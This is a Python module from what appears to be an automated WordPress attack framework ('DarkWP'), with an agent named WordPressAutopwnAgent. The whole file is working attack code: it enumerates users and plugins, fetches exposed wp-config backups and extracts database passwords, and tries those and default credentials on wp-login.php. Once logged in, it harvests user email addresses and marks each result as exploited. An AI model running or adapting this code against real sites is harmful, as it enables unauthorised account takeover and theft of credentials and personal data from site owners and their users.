# agents/tier12.py — DarkWP otonomi: WordPressAutopwnAgent
import sys, re, json
dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent

PLUGINS = ("contact-form-7","elementor","woocommerce","akismet","wordfence","wordpress-seo",
           "jetpack","wp-file-manager","revslider","LayerSlider","updraftplus","duplicator",
           "wpforms-lite","all-in-one-wp-migration","really-simple-ssl","redirection",
           "cookie-law-info","siteorigin-panels","fw-extensions","w3-total-cache")
THEMES = ("twentytwentyfour","twentytwentythree","twentytwenty","astra","hello-elementor","Divi")
BACKUPS = ("/wp-config.php.bak","/wp-config.php.old","/wp-config.php~","/wp-config.php.save",
           "/wp-config.php.txt","/wp-config.bak","/wp-config.txt","/.wp-config.php.swp",
           "/wp-content/debug.log","/wp-content/backup-db.sql","/wp-content/uploads/backup.sql")


def _json(r):
    if r is None: return None
    try: return r.json()
    except Exception:
        try: return json.loads(r.text)
        except Exception: return None


class WordPressAutopwnAgent(Agent):
    name = "WordPressAutopwnAgent"

    def _base(self, bus):
        return (bus.target or "").split("?")[0].split("#")[0].rstrip("/")

    def _is_wp(self, bus, http):
        tech = [str(t).lower() for t in (bus.data.get("tech") or [])]
        if any("wordpress" in t for t in tech): return True
        try:
            r = http.request(self._base(bus) + "/wp-json/", timeout=10)
            if r and r.status_code == 200 and ("namespaces" in (r.text or "") or "wp" in (r.text or "").lower()[:300]):
                return True
        except Exception: pass
        return False

    def followup(self, bus, http):
        if bus.data.get("_wp_auto"): return
        bus.data["_wp_auto"] = True
        if not self._is_wp(bus, http): return
        base = self._base(bus)
        wp = bus.data.setdefault("wp", {"base": base, "plugins": {}, "themes": {}, "users": [], "version": None})
        bus.log("\n[A60] WordPressAutopwnAgent")
        self._version(bus, http, base, wp)
        self._users(bus, http, base, wp)
        self._rest(bus, http, base, wp)
        self._plugins(bus, http, base, wp)
        self._themes(bus, http, base, wp)
        self._backups(bus, http, base, wp)
        self._xmlrpc(bus, http, base, wp)
        self._login(bus, http, base, wp)
        self._harvest(bus, http, base, wp)

    def _version(self, bus, http, base, wp):
        try:
            r = http.request(base + "/readme.html", timeout=12)
            if r and r.status_code == 200:
                m = re.search(r"Version\s*([0-9][0-9.]{1,15})", r.text or "")
                if m:
                    wp["version"] = m.group(1)
                    bus.add_finding("WordPress versiyonu", "Info", base + "/readme.html", "v=" + m.group(1), category="WP")
        except Exception: pass

    def _users(self, bus, http, base, wp):
        try:
            r = http.request(base + "/wp-json/wp/v2/users?per_page=100", timeout=12)
            data = _json(r)
            if isinstance(data, list):
                us = [u.get("slug") or u.get("name") for u in data if isinstance(u, dict)]
                wp["users"] = us
                if us:
                    bus.add_finding("WordPress kullanici listesi (REST)", "Medium",
                        base + "/wp-json/wp/v2/users", "users=%d" % len(us),
                        ", ".join(str(x) for x in us[:10]), confidence="kesin", category="WP")
        except Exception: pass

    def _rest(self, bus, http, base, wp):
        try:
            r = http.request(base + "/wp-json/", timeout=12)
            data = _json(r)
            if isinstance(data, dict):
                ns = data.get("namespaces") or []
                wp["namespaces"] = ns
                if any("wc/v" in str(n) for n in ns):
                    rr = http.request(base + "/wp-json/wc/v3/products?per_page=100", timeout=12)
                    dd = _json(rr)
                    if isinstance(dd, list) and dd:
                        bus.add_finding("WooCommerce urun verisi acik", "High",
                            base + "/wp-json/wc/v3/products", "products=%d" % len(dd),
                            ", ".join(str(p.get("name")) for p in dd[:5]), exploited=True, confidence="kesin", category="WP")
        except Exception: pass

    def _plugins(self, bus, http, base, wp):
        for slug in PLUGINS:
            if getattr(bus, "stopping", None) and bus.stopping(): break
            try:
                r = http.request(base + "/wp-content/plugins/" + slug + "/readme.txt", timeout=8)
                if r and r.status_code == 200 and "stable tag" in (r.text or "").lower():
                    m = re.search(r"Stable tag:\s*([0-9A-Za-z.\-]+)", r.text or "", re.I)
                    wp["plugins"][slug] = m.group(1) if m else "?"
            except Exception: pass
        if wp["plugins"]:
            bus.add_finding("WordPress eklentileri", "Info", base, "plugins=%d" % len(wp["plugins"]),
                ", ".join("%s:%s" % kv for kv in list(wp["plugins"].items())[:8]), category="WP")

    def _themes(self, bus, http, base, wp):
        for slug in THEMES:
            if getattr(bus, "stopping", None) and bus.stopping(): break
            try:
                r = http.request(base + "/wp-content/themes/" + slug + "/style.css", timeout=8)
                if r and r.status_code == 200:
                    m = re.search(r"Version:\s*([0-9A-Za-z.\-]+)", r.text or "")
                    wp["themes"][slug] = m.group(1) if m else "?"
            except Exception: pass
        if wp["themes"]:
            bus.add_finding("WordPress temalari", "Info", base, "themes=%d" % len(wp["themes"]),
                ", ".join("%s:%s" % kv for kv in list(wp["themes"].items())[:5]), category="WP")

    def _backups(self, bus, http, base, wp):
        for path in BACKUPS:
            if getattr(bus, "stopping", None) and bus.stopping(): break
            try:
                r = http.request(base + path, timeout=10)
                if r and r.status_code == 200 and r.text and len(r.text) > 30:
                    txt = r.text
                    if "DB_" in txt or "<?php" in txt or "CREATE TABLE" in txt or "debug" in path:
                        bus.add_finding("WordPress yedek/config ifsasi", "High", base + path,
                            detail="len=%d" % len(txt), evidence=txt[:200], confidence="kesin",
                            how="backup/config", category="WP")
                        m1 = re.search(r"define\(\s*['\"]DB_USER['\"]\s*,\s*['\"]([^'\"]+)", txt)
                        m2 = re.search(r"define\(\s*['\"]DB_PASSWORD['\"]\s*,\s*['\"]([^'\"]+)", txt)
                        if m1 and m2:
                            try: bus.data["creds"].append({"source": "wp-config", "raw": {"USER": m1.group(1), "PASSWORD": m2.group(1)}})
                            except Exception: pass
            except Exception: pass

    def _xmlrpc(self, bus, http, base, wp):
        try:
            payload = '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>'
            r = http.request(base + "/xmlrpc.php", "POST", data=payload,
                             headers={"Content-Type": "text/xml"}, timeout=12, allow_redirects=False)
            if r and r.status_code == 200 and "methodResponse" in (r.text or ""):
                bus.add_finding("XML-RPC acik", "Low", base + "/xmlrpc.php", "system.listMethods",
                                category="WP")
        except Exception: pass

    def _login(self, bus, http, base, wp):
        cands = []
        try:
            for c in (bus.data.get("creds") or []):
                raw = c.get("raw") or {}
                u = next((raw[k] for k in raw if str(k).upper() in
                          ("DB_USER","MYSQL_USER","USER","USERNAME","WORDPRESS_USER","WP_USER")), None)
                p = next((raw[k] for k in raw if str(k).upper() in
                          ("DB_PASS","DB_PASSWORD","PASSWORD","PASS","WORDPRESS_PASSWORD","WP_PASS")), None)
                if u and p: cands.append((u, p))
        except Exception: pass
        for u, p in (getattr(dw, "DEFAULT_CREDS", []) or []):
            cands.append((u, p))
        seen = set(); uniq = []
        for u, p in cands:
            k = (u, p)
            if k in seen: continue
            seen.add(k); uniq.append(k)
        lf_url = base + "/wp-login.php"
        try: http.request(lf_url, "GET", timeout=15)
        except Exception: pass
        for u, p in uniq[:8]:
            if getattr(bus, "stopping", None) and bus.stopping(): break
            try:
                data = {"log": u, "pwd": p, "wp-submit": "Log In",
                        "redirect_to": base + "/wp-admin/", "testcookie": "1"}
                r = http.request(lf_url, "POST", data=data, timeout=15, allow_redirects=True)
                if not r: continue
                ck = False
                try:
                    ck = any(str(c.name).startswith("wordpress_logged_in") for c in (http._shared_cookies or []))
                except Exception: ck = False
                if ck or ("wp-admin" in (r.url or "")) or ("dashboard" in (r.text or "").lower() and "logout" in (r.text or "").lower()):
                    bus.data["authenticated"] = True
                    bus.add_finding("WordPress admin girisi", "Critical", lf_url,
                        detail="%s:%s" % (u, p), evidence="wp-login.php basarili",
                        exploited=True, confidence="kesin", how="wp-login.php", category="WP")
                    return True
            except Exception: pass
        return False

    def _harvest(self, bus, http, base, wp):
        # public icerik
        try:
            r = http.request(base + "/wp-json/wp/v2/posts?per_page=100", timeout=12)
            d = _json(r)
            if isinstance(d, list) and d:
                wp["posts"] = len(d)
                bus.add_finding("WordPress REST icerik ifsasi", "Low",
                    base + "/wp-json/wp/v2/posts", "posts=%d" % len(d),
                    ", ".join(str(x.get("title",{}).get("rendered"))[:40] for x in d[:3] if isinstance(x,dict)),
                    category="WP")
        except Exception: pass
        # login olduysa admin ice girdikten sonra veri
        if bus.data.get("authenticated"):
            try:
                r = http.request(base + "/wp-admin/users.php", timeout=12)
                if r and r.status_code == 200 and "users.php" in (r.text or "").lower():
                    wp["admin_users_page"] = True
            except Exception: pass
            try:
                r = http.request(base + "/wp-json/wp/v2/users?context=edit&per_page=100", timeout=12)
                d = _json(r)
                if isinstance(d, list) and d:
                    emails = [x.get("email") for x in d if isinstance(x, dict) and x.get("email")]
                    if emails:
                        bus.add_finding("WordPress kullanici e-postalari (auth)", "High",
                            base + "/wp-json/wp/v2/users?context=edit", "emails=%d" % len(emails),
                            ", ".join(str(e) for e in emails[:8]), exploited=True, confidence="kesin",
                            category="WP")
            except Exception: pass
